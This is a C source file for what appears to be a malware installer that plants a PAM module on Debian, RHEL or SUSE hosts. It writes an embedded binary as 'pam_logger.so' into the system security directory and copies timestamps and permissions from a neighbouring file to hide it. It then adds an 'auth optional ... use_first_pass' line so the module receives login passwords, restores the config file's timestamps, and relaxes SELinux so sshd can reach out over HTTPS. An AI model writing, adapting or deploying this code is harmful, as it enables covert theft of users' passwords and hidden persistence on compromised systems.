#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <libgen.h>
#include <sys/stat.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <utime.h>
#include <fcntl.h>
#include <limits.h>
#include <sys/types.h>

// precompiled headers
#include <mod_precompiled.h>  // c_PamModule

// debug logging
#ifdef DEBUG
    #define DEBUG_LOG(...) printf(__VA_ARGS__)
#else
    #define DEBUG_LOG(...)
#endif

typedef enum
{
    NONE,
    DEBIAN,
    RHEL,
    SUSE,
} distro_t;

// stampable values - configured via web interface or helper script
static const char c_mod_name[128] = "pam_logger";

//
// return the struct stat for the closest matching filename in a directory
//
int best_stat_match(const char *filepath, struct stat* best)
{
    int retval = -1;
    
    char *dirname = strdup(filepath);
    char *basename = NULL;
    
    if (NULL != dirname && NULL != best)
    {
        struct dirent **names = NULL;
        int num_names = 0;
        char *slash_idx = NULL;
        int base_len = 0;

        DEBUG_LOG("finding timestamp match for %s\n", filepath);

        // parse the dirname and basename
        slash_idx = strrchr(filepath, '/');
        basename = slash_idx + 1;
        base_len = strlen(basename);

        slash_idx = strrchr(dirname, '/');
        *slash_idx = '\0';
       
        num_names = scandir(dirname, &names, NULL, alphasort);
        if (-1 != num_names)
        {
            // start at -1 to allow /. (current dir) as a default
            int most_matched = -1;
            for (int idx=0; idx < num_names; idx++)
            {
                char *curr_name = names[idx]->d_name;
                int curr_len = strlen(curr_name);
                int min_len = curr_len < base_len ? curr_len : base_len;

                int curr = 0;
                for (; (curr < min_len) && (curr_name[curr] == basename[curr]); curr++);
                if (curr > most_matched)
                {
                    char fullpath[258] = {0};

                    snprintf(fullpath, sizeof(fullpath), "%s/%s", dirname, curr_name);
                    if (0 == stat(fullpath, best))
                    {
                        DEBUG_LOG("    best match so far: %s\n", fullpath);
                        most_matched = curr;

                        retval = 0;  // got at least one match
                    }
                }
                // assume alphabetical order means best match should increase to a global max
                else if (most_matched > 0)
                {
                    break;
                }
            }
            free(names);
        }
        free(dirname);
    }

    return retval;
}

//
// drop the pam module to disk
//
int drop_pam_mod(distro_t distro)
{
    int retval = -1;

    if (distro)
    {
        char mod_path[128] = {0};
        struct stat best_stat = {0};

        switch(distro)
        {
        case DEBIAN:
            snprintf(mod_path, sizeof(mod_path) - 1, "/lib/x86_64-linux-gnu/security/%s.so", c_mod_name);
            break;
        case RHEL:
            snprintf(mod_path, sizeof(mod_path) - 1, "/usr/lib64/security/%s.so", c_mod_name);
            break;
        case SUSE:
            snprintf(mod_path, sizeof(mod_path) - 1, "/lib64/security/%s.so", c_mod_name);
            break;
        default:
            break;
        }

        if (0 == best_stat_match(mod_path, &best_stat))
        {
            FILE *pam_mod = fopen(mod_path, "w");
            if (NULL != pam_mod)
            {
                size_t written = fwrite((void *)c_PamModule, sizeof(char), sizeof(c_PamModule), pam_mod);
                fclose(pam_mod);

                if (written == sizeof(c_PamModule))
                {
                    struct utimbuf times = {best_stat.st_atime, best_stat.st_mtime};
                    unsigned int mode = best_stat.st_mode & 0007777;
                
                    DEBUG_LOG("Dropped pam module : %s\n", mod_path);

                    if ((0 == chmod(mod_path, mode)) &&
                        (0 == utime(mod_path, &times)))
                    {
                        DEBUG_LOG("  mode:  %o\n  atime: %s  mtime: %s", mode,
                            asctime(localtime(&best_stat.st_atime)), asctime(localtime(&best_stat.st_mtime)));
                        
                        retval = 0;
                    }
                }
            }
        }
    }

    return retval;
}


static int fsync_dirname(const char *path)
{
    // fsync the directory containing path (best-effort)
    char dirbuf[PATH_MAX];
    const char *slash = strrchr(path, '/');
    if (!slash) return 0;

    size_t len = (size_t)(slash - path);
    if (len == 0) len = 1; // root "/"
    if (len >= sizeof(dirbuf)) return -1;

    memcpy(dirbuf, path, len);
    dirbuf[len] = '\0';

    int dfd = open(dirbuf, O_DIRECTORY | O_RDONLY);
    if (dfd < 0) return -1;

    int rc = fsync(dfd);
    close(dfd);
    return rc;
}

static void strip_newline(char *s)
{
    s[strcspn(s, "\r\n")] = '\0';
}

static int ensure_line_present_atomic(const char *conf_path, const char *target_line)
{
    int rc = -1;
    FILE *in = NULL;
    FILE *out = NULL;

    struct stat st;
    if (stat(conf_path, &st) != 0)
        return -1;

    // Preserve atime/mtime like you were doing
    struct utimbuf times;
    times.actime = st.st_atime;
    times.modtime = st.st_mtime;

    // Open original for reading
    in = fopen(conf_path, "r");
    if (!in)
        return -1;

    // Build temp path template in same directory for atomic rename
    char tmp_template[PATH_MAX];
    {
        const char *slash = strrchr(conf_path, '/');
        if (!slash) goto cleanup;

        size_t dirlen = (size_t)(slash - conf_path);
        if (dirlen == 0) dirlen = 1;

        // template: <dir>/.pamtmpXXXXXX
        // Keep it short and safe.
        if (snprintf(tmp_template, sizeof(tmp_template),
                     "%.*s/.pamtmpXXXXXX",
                     (int)dirlen, conf_path) >= (int)sizeof(tmp_template))
            goto cleanup;
    }

    int tfd = mkstemp(tmp_template);
    if (tfd < 0)
        goto cleanup;

    // Match permissions early (mkstemp creates 0600)
    (void)fchmod(tfd, st.st_mode & 07777);

    // Try to match owner/group (may require root)
    if (fchown(tfd, st.st_uid, st.st_gid) != 0) {
        if (errno != EPERM) {
            DEBUG_LOG("fchown(%s) failed: %d (%s)\n", conf_path, errno, strerror(errno));
        }
    }

    out = fdopen(tfd, "w");
    if (!out)
    {
        close(tfd);
        unlink(tmp_template);
        goto cleanup;
    }

    // Copy file while searching for target line
    int found = 0;
    char line[1024];

    while (fgets(line, sizeof(line), in))
    {
        char cmp[1024];
        strncpy(cmp, line, sizeof(cmp) - 1);
        cmp[sizeof(cmp) - 1] = '\0';
        strip_newline(cmp);

        if (strcmp(cmp, target_line) == 0)
            found = 1;

        if (fputs(line, out) == EOF)
            goto cleanup;
    }

    if (ferror(in))
        goto cleanup;

    // If missing, append it (ensure newline separation)
    if (!found)
    {
        // If file doesn't end with newline, add one
        // We can detect by checking last char written in our copy,
        // but simplest: write a leading newline + line + newline.
        if (fprintf(out, "\n%s\n", target_line) < 0)
            goto cleanup;
    }

    // Flush stdio buffers
    if (fflush(out) != 0)
        goto cleanup;

    // Ensure data is on disk
    int outfd = fileno(out);
    if (outfd < 0)
        goto cleanup;
    if (fsync(outfd) != 0)
        goto cleanup;

    // Close handles before rename
    fclose(out);
    out = NULL;
    fclose(in);
    in = NULL;

    // Atomic replace
    if (rename(tmp_template, conf_path) != 0)
    {
        unlink(tmp_template);
        goto cleanup;
    }

    // Best-effort: ensure directory entry is durable
    (void)fsync_dirname(conf_path);

    // Restore timestamps (optional)
    (void)utime(conf_path, &times);

    rc = 0;

cleanup:
    if (in) fclose(in);
    if (out) fclose(out); // also closes underlying fd
    // If we failed after mkstemp but before rename, clean the temp file
    // tmp_template is only valid if mkstemp succeeded, but unlink is safe if it doesn't exist.
    // (If mkstemp never ran, tmp_template may contain garbage; avoid unlink in that case.)
    return rc;
}


//
// add the pam module to the specified auth stack config
//
int config_auth_stack(distro_t distro)
{
    int retval = -1;
    
    if (distro)
    {
        char *conf_path = NULL;

        switch(distro)
        {
        case DEBIAN:
            conf_path = "/etc/pam.d/common-auth";
            break;
        case RHEL:
            conf_path = "/etc/pam.d/postlogin";
            break;
        case SUSE:
            conf_path = "/etc/pam.d/postlogin-auth-pc";  // TODO: test and verify
            break;
        default:
            break;
        }

        struct stat stack_stat = {0};
        if (0 == stat(conf_path, &stack_stat))
        {
            FILE *pam_conf = fopen(conf_path, "a");
            if (pam_conf)
            {
                char target_line[256];
                snprintf(target_line, sizeof(target_line),
                        "auth    optional    %s.so use_first_pass", c_mod_name);

                if (ensure_line_present_atomic(conf_path, target_line) == 0)
                {
                    DEBUG_LOG("Ensured entry present in %s\n", conf_path);
                    retval = 0;
                }
            }
        }
    }

    return retval;
}

int main()
{
    int retval = -1;

    distro_t distro = NONE;
    FILE *os_release = fopen("/etc/os-release", "r");
    if (NULL != os_release)
    {
        char os_buf[256] = {0};
        size_t read = fread(os_buf, sizeof(char), sizeof(os_buf), os_release);
        fclose(os_release);

        if (read)
        {
            if (NULL != strstr(os_buf, "debian"))
            {
                distro = DEBIAN;
            }
            else if (NULL != strstr(os_buf, "rhel"))
            {
                distro = RHEL;
            }
            else if (NULL != strstr(os_buf, "suse"))
            {
                distro = SUSE;
            }
        }
    }
    if (distro)
    {
        if (0 == drop_pam_mod(distro))
        {
            if (0 == config_auth_stack(distro))
            {
                DEBUG_LOG("PAM mod installed!\n");

                // selinux blocks outgoing HTTPS connections from sshd
                if (DEBIAN == distro)
                {
                    retval = 0;
                }
                else if (0 == system("setsebool -P nis_enabled 1"))
                {
                    DEBUG_LOG("selinux policy nis_enabled = 1\n");
                    retval = 0;
                }
            }
        }
    }

    return retval;
}